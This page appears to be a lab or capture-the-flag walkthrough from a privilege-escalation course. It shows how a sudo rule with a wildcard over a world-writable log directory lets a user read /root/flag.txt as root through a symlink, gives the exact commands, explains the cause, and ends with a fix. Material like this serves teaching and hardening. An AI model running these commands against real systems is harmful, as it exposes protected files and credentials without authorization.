# C03 · Station D — sudo wildcard and a symlink · ★★☆☆

> [[Chapter-03-Overview]] · Previous: [[C03-Station-C-LD_PRELOAD-env_keep]] · Next: [[C03-Station-E-Eval-Injection]]
> Host: `target-sudo`

The rule lets root's `cat` read any name ending in `.log` under `/var/log/app`. That directory is writable. You do not put a program there. `cat` only reads. You create a symlink whose name ends in `.log`.

## Spot it

```bash
sudo -l
ls -ld /var/log/app
```

The rule is `(ALL) NOPASSWD: /usr/bin/cat /var/log/app/*.log`. The directory is mode `0777`.

The `*` is in the sudoers rule. You do not type a star. Sudo compares the filename you pass with that pattern. This is not the `tar *` attack in Chapter 02, where the shell turns `*` into a list of filenames.

## Do it

`pwn.log` does not exist until you create it.

```bash
ln -s /root/flag.txt /var/log/app/pwn.log
ls -la /var/log/app/pwn.log
sudo /usr/bin/cat /var/log/app/pwn.log
```

`ls` shows `pwn.log -> /root/flag.txt`. The leading `l` means symlink. The file stores a path. `cat`, running as root, follows it and prints the flag.

This is a root file read, not a shell. A password you find this way goes back to `sudo -l` as that user.

## Why

Sudo allows the command because the string ends in `.log`. It does not look at where the name points. `cat` opens the path, and the kernel follows the symlink. The process is root, so the flag opens.

## Fix

Do not put a `*` in a sudo rule over a directory a user can write. `chmod 755 /var/log/app`.
